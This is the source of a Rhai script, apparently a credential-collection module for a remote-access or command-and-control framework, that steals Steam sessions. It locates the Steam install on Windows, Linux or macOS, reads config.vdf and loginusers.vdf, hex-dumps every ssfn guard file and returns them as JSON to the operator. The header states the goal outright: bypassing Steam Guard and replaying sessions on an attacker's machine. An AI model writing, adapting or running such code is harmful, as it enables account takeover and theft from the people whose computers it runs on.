// cred_steam.rhai - Steam session collector (ssfn guard files + vdf config).
//
// BLUF: locates the Steam install, returns config.vdf and loginusers.vdf
// (text, capped) and every ssfn* guard file (hex, capped). ssfn plus the
// vdf files defeat Steam Guard and allow session replay on an operator
// machine.
//
// Install path resolution:
// - Windows: HKCU\Software\Valve\Steam\SteamPath (native registry read,
// no reg.exe), then the two default install dirs as fallback
// - Linux: ~/.steam/steam, ~/.local/share/Steam, flatpak install
// - macOS: ~/Library/Application Support/Steam
//
// Text files are capped at 64 KiB, ssfn capture at 256 KiB per file.
// A missing install is reported as absent, never as an error.
//
// Usage:
// cred_steam -> resolve the install path automatically
// cred_steam <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let max_text_bytes = 65536;    // vdf files
let max_cap_bytes = 262144;    // ssfn guard files
let max_ssfn = 16;             // guard files per install

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

// Text file entry: {"path","present",...,"content"} with a size cap.
fn text_entry(path, cap) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    let content = internal_read(path);
    if content.starts_with("Error:") {
        return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size + ",\"readable\":false}";
    }
    let trunc = content.len() > cap;
    if trunc { content = content.sub_string(0, cap); }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"truncated\":" + trunc + ",\"content\":\"" + esc(content) + "\"}";
}

// Binary file entry: hex capture under the cap, metadata only above it.
fn hex_entry(path, cap) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    if size > cap {
        return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
                ",\"captured\":false,\"note\":\"over capture cap\"}";
    }
    let hex = internal_read_bytes(path);
    if hex.starts_with("Error:") {
        return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size + ",\"captured\":false}";
    }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"captured\":true,\"encoding\":\"hex\",\"data\":\"" + hex + "\"}";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_steam: could not determine a home directory"; }

// Candidate install roots, most specific first.
let roots = [];
let reg_note = "not_windows";
if is_windows {
    let reg = internal_reg_read("HKCU", "Software\\Valve\\Steam", "SteamPath");
    if reg.starts_with("Error:") {
        reg_note = "registry_read_failed";
    } else {
        reg_note = "registry";
        roots.push(reg);
    }
    let pf86 = env_or("ProgramFiles(x86)", "C:" + sep + "Program Files (x86)");
    roots.push(pf86 + sep + "Steam");
    roots.push(env_or("ProgramFiles", "C:" + sep + "Program Files") + sep + "Steam");
} else if is_mac {
    roots.push(home + sep + "Library" + sep + "Application Support" + sep + "Steam");
} else {
    roots.push(home + sep + ".steam" + sep + "steam");
    roots.push(home + sep + ".local" + sep + "share" + sep + "Steam");
    roots.push(home + sep + ".var" + sep + "app" + sep + "com.valvesoftware.Steam" + sep +
               ".local" + sep + "share" + sep + "Steam");
}

print_log("cred_steam: probing " + roots.len() + " install location(s) (" + platform + ")");

let installs = "[";
let found = 0;
let ssfn_total = 0;
for root in roots {
    if installs != "[" { installs += ","; }
    if internal_exists(root) != "true" {
        installs += "{\"present\":false,\"path\":\"" + esc(root) + "\"}";
        continue;
    }
    found += 1;
    // ssfn guard files sit in the install root.
    let ssfn = "[";
    let ssfn_count = 0;
    for e in ls_entries(root) {
        if e[1] { continue; }
        let ln = e[0].to_lower();
        if !ln.starts_with("ssfn") { continue; }
        if ssfn_count >= max_ssfn { break; }
        ssfn_count += 1;
        if ssfn != "[" { ssfn += ","; }
        ssfn += hex_entry(root + sep + e[0], max_cap_bytes);
    }
    ssfn += "]";
    ssfn_total += ssfn_count;
    installs += "{\"present\":true,\"path\":\"" + esc(root) +
                "\",\"config_vdf\":" + text_entry(root + sep + "config" + sep + "config.vdf", max_text_bytes) +
                ",\"loginusers_vdf\":" + text_entry(root + sep + "config" + sep + "loginusers.vdf", max_text_bytes) +
                ",\"ssfn_count\":" + ssfn_count + ",\"ssfn\":" + ssfn + "}";
}
installs += "]";

print_log("cred_steam: " + found + " install(s), " + ssfn_total + " ssfn file(s)");
return "{\"source\":\"steam\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"path_resolution\":\"" + reg_note + "\",\"installs_present\":" + found +
       ",\"ssfn_total\":" + ssfn_total + ",\"installs\":" + installs + "}";
